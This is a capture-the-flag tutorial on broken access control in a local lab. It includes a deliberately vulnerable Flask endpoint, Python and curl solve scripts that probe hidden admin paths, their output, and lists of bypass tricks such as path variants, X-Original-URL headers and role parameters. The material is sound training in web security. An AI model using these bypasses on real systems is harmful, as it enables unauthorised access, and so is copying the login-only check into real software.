# Broken Access Control (Vertical Privilege Escalation)

> **Category:** Web · Auth · **Difficulty:** Beginner · **Lab demo:** `solves/s25_bac.py` (verified ✔)
> **Related:** [26 IDOR](../../challenge-types/idor/README.md) (horizontal: other users' objects) · [38 API authorization](../../challenge-types/api-authorization-flaws/README.md) · [02 Directory discovery](../../challenge-types/directory-and-file-discovery/README.md)
> **Practice first:** exercise W25 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** The server fails to check **whether your role may perform an action**. Typically the admin UI is hidden from normal users, but the admin endpoints still respond to anyone logged in (or to anyone at all).
- **Objective:** Reach admin functions or data as a normal (or anonymous) user.
- **Concepts:** Authentication (who you are) vs authorization (what you may do); "security through UI hiding"; role checks per endpoint.
- **Why organisers use it:** It's OWASP's #1 web risk (A01: Broken Access Control) and teaches you to stop trusting the UI.
- **Difficulty:** Beginner, provided you can find the endpoint.

## Recognition
- **Descriptions:** "Only admins see the report button", "The admin panel isn't linked for regular users", "We hide sensitive features".
- **Signals:** UI elements toggled by role; JS bundles containing admin routes ([04](../../challenge-types/javascript-analysis/README.md)); predictable admin paths (`/admin/…`); role values in client-side state (hidden fields, cookies, localStorage); 302 redirects to login whose *body* still contains the admin page.
- **Distinguish:** [26 IDOR](../../challenge-types/idor/README.md) is about *which object* (another user's note); this guide is about *which function* (admin actions).

## Prerequisites
- **Essential:** Hiding a link is not authorization. Every request must be checked server-side for both "logged in?" **and** "allowed to do this?".
- **Helpful (common flaw patterns):**
  - Checks login but not role (this demo).
  - Checks role on the page (`/admin`) but not on the API it calls (`/api/admin/...`).
  - Role taken from the client: hidden `role` field, `X-Role` header, `isAdmin` cookie, URL `?admin=true`.
  - Redirect without `return`: the server sends `302 Location: /login` **with the full admin page in the body**.
  - Method-based checks: `GET /admin/delete` blocked, but `POST` is not.
  - Path normalisation: `/admin` blocked but `/ADMIN`, `/admin/`, `/admin;/`, `/./admin`, `//admin`, `/admin%2f` aren't.
- **Advanced:** Multi-tenant boundaries; proxy-level blocks bypassed via `X-Original-URL` / `X-Rewrite-URL` headers (IIS/Symfony).

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp (two browsers or containers) | Replay admin requests with a user's cookie | Autorize extension automates "same request, lower privilege" |
| curl | Path and method variants | `curl -i -X POST http://t/admin/report` |
| directory_enum_helper / ffuf | Find admin endpoints | wordlist with `admin`, `manage`, `internal`, `report`, `users` |
| source_mapper.py | Admin routes leaked in JS | — |

### Scripts and automation
- **Privilege-diff tester:** replay a list of endpoints as admin/user/anonymous and compare:
  ```python
  import requests
  ENDPOINTS = ["/bac/admin/report", "/api/admin/users", "/admin/delete?id=1"]
  SESS = {"user": {"bac_session": "USER_TOKEN"}, "anon": {}}
  for ep in ENDPOINTS:
      row = [f"{who}={requests.get(BASE+ep, cookies=c, allow_redirects=False).status_code}" for who, c in SESS.items()]
      print(ep, *row)
  ```
- **Burp Autorize** does this automatically while you browse as admin (when you have admin credentials for testing).

## Solving workflow
1. **Collect admin endpoint candidates:** JS bundles, robots/sitemap, API specs, predictable names, error messages, and the admin's UI if you ever see screenshots or docs.
2. **Request each one with your low-privilege session.** *Interpret:* 200 with data means broken. 403 means it's checked (try variants). 302 means read the body anyway (`allow_redirects=False`).
3. **Request each one with no session.** *Why:* tells you exactly what the server checks.
4. **Try variants** for blocked ones: method change, path normalisation tricks, trailing slash, case, `X-Original-URL`.
5. **Check client-held role data:** hidden fields, cookies, JWT claims, JSON response fields that you could submit back ([38](../../challenge-types/api-authorization-flaws/README.md)).

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Regular users don't even see the admin report button, so they can't reach it."* Target: `http://localhost:5000/bac/`.

**Vulnerable code** (the dashboard hides the link; the endpoint checks only that a session exists):
<!-- BEGIN lab-source routes/auth.py:bac_dash -->
_Vulnerable code: `challenges/web/scripts/lab/routes/auth.py`_

```python
@bp.get("/bac/dashboard")
def bac_dash():
    s = SESSIONS25.get(request.cookies.get("bac_session", ""))
    if not s:
        return "login first\n", 401
    admin_link = '<a href="/bac/admin/report">Admin report</a>' if s["role"] == "admin" else ""
    return f"<p>Hi {s['user']} ({s['role']})</p>{admin_link}"   # link hidden for users
```
<!-- END lab-source routes/auth.py:bac_dash -->
<!-- BEGIN lab-source routes/auth.py:bac_report -->
_Vulnerable code: `challenges/web/scripts/lab/routes/auth.py`_

```python
@bp.get("/bac/admin/report")
def bac_report():
    if request.cookies.get("bac_session", "") not in SESSIONS25:   # checks login, not role
        return "login first\n", 401
    return {"report": "quarterly numbers", "flag": FLAGS["25"]}
```
<!-- END lab-source routes/auth.py:bac_report -->

**Solve script:**
<!-- BEGIN demo-code s25 -->
_File: `challenges/web/scripts/lab/solves/s25_bac.py`_

```python
"""25 Broken access control: the admin link is hidden for normal users, but the endpoint
behind it only checks that you are logged in."""
import requests
from common import BASE, step, show, find_flag, done

s = requests.Session()
s.post(f"{BASE}/bac/register", data={"user": "player"})
step("Dashboard as a normal user (no admin link)")
show("dashboard", s.get(f"{BASE}/bac/dashboard").text)
flag = None
step("Guess admin paths (from JS, robots, naming patterns) and request them directly")
for p in ["/bac/admin", "/bac/admin/users", "/bac/admin/report"]:
    r = s.get(BASE + p)
    print(f"    {p:20} -> {r.status_code} {r.text.strip()[:80]}")
    if find_flag(r.text):
        flag = find_flag(r.text)
step("Same request without any session, to see what the server actually checks")
show("no session", requests.get(f"{BASE}/bac/admin/report").status_code)
done(flag)
```
<!-- END demo-code s25 -->

**Actual output:**
<!-- BEGIN demo-output s25 -->
```text
$ python3 solves/s25_bac.py
[*] Dashboard as a normal user (no admin link)
    dashboard: <p>Hi player (user)</p>
[*] Guess admin paths (from JS, robots, naming patterns) and request them directly
    /bac/admin           -> 404 <!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<
    /bac/admin/users     -> 404 <!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<
    /bac/admin/report    -> 200 {"flag":"FLAG{hidden_button_is_not_authorization}","report":"quarterly numbers"}
[*] Same request without any session, to see what the server actually checks
    no session: 401
[+] FLAG: FLAG{hidden_button_is_not_authorization}
```
<!-- END demo-output s25 -->

**Interpretation:** As `player (user)` the dashboard shows no link. Guessing common admin paths found `/bac/admin/report` → **200 with the flag**. Without any session it's 401, so the server checks *authentication* but not *role*.

**Why it works:** Authorization lived in the template (whether to render a link), not in the endpoint. Each privileged handler must verify `session.role == "admin"` itself (ideally via a decorator applied to every admin route).

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s25 -->
_File: `challenges/web/scripts/lab/solves/s25_bac.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 25 Broken access control from a Kali terminal: log in as a normal user, request admin paths directly with the same cookie jar.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; J=/tmp/wk/w25.jar; rm -f $J
curl -s -c $J -b $J -X POST -d user=player $T/bac/register >/dev/null
for p in /bac/admin /bac/admin/users /bac/admin/report; do
  printf '%-20s %s\n' "$p" "$(curl -s -b $J -o /tmp/wk/w25.$$ -w '%{http_code}' $T$p) $(head -c 90 /tmp/wk/w25.$$)"
  cat /tmp/wk/w25.$$ >> /tmp/wk/w25.all
done
echo "[*] without a session: $(curl -s -o /dev/null -w '%{http_code}' $T/bac/admin/report)"
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w25.all | head -1)"; rm -f /tmp/wk/w25.all /tmp/wk/w25.$$
```
<!-- END demo-kali s25 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s25 -->
```text
$ bash solves/s25_bac.sh
/bac/admin           404 <!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requ
/bac/admin/users     404 <!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requ
/bac/admin/report    200 {"flag":"FLAG{hidden_button_is_not_authorization}","report":"quarterly numbers"}
[*] without a session: 401
[+] FLAG: FLAG{hidden_button_is_not_authorization}
```
<!-- END demo-kali-output s25 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Following redirects automatically:** you miss the admin HTML in the 302 body. Use `allow_redirects=False`.
- **Only testing GET:** state-changing admin actions are POST/DELETE.
- **Giving up on 403:** try path and method variants and the override headers.
- **Dead end:** consistent 403 across variants, and roles only come from a server-side session. Look for ways to *become* admin instead ([38](../../challenge-types/api-authorization-flaws/README.md) mass assignment, [07](../../challenge-types/cookie-and-session-analysis/README.md) cookies).

### Advanced techniques and variations
- **`X-Original-URL: /admin`** with `GET /` (bypasses front-end path ACLs on some frameworks).
- **Parameter-based roles:** `?role=admin`, `&debug=1`, `isAdmin=true` in the registration form.
- **Referer-based checks:** `Referer: http://t/admin` makes some apps believe you came from the admin panel.
- **GraphQL:** admin mutations exposed in the schema with no resolver-level checks ([35](../../challenge-types/graphql-vulnerabilities/README.md)).

## Quick reference
| | |
|---|---|
| **Recognise** | role-hidden UI; admin paths in JS; "users don't see it" |
| **First 3 actions** | harvest admin paths (JS/robots/spec) · request each as user and as anon · read 302 bodies |
| **Tools** | Burp (+Autorize), curl, source_mapper.py, ffuf |
| **Key tricks** | method switch · `/ADMIN`, `/admin/`, `/admin;/`, `//admin` · `X-Original-URL` · `?role=admin` |
| **Next steps** | admin function found → use it to reach the flag |
| **Pitfalls** | auto-following redirects, GET-only, stopping at 403 |
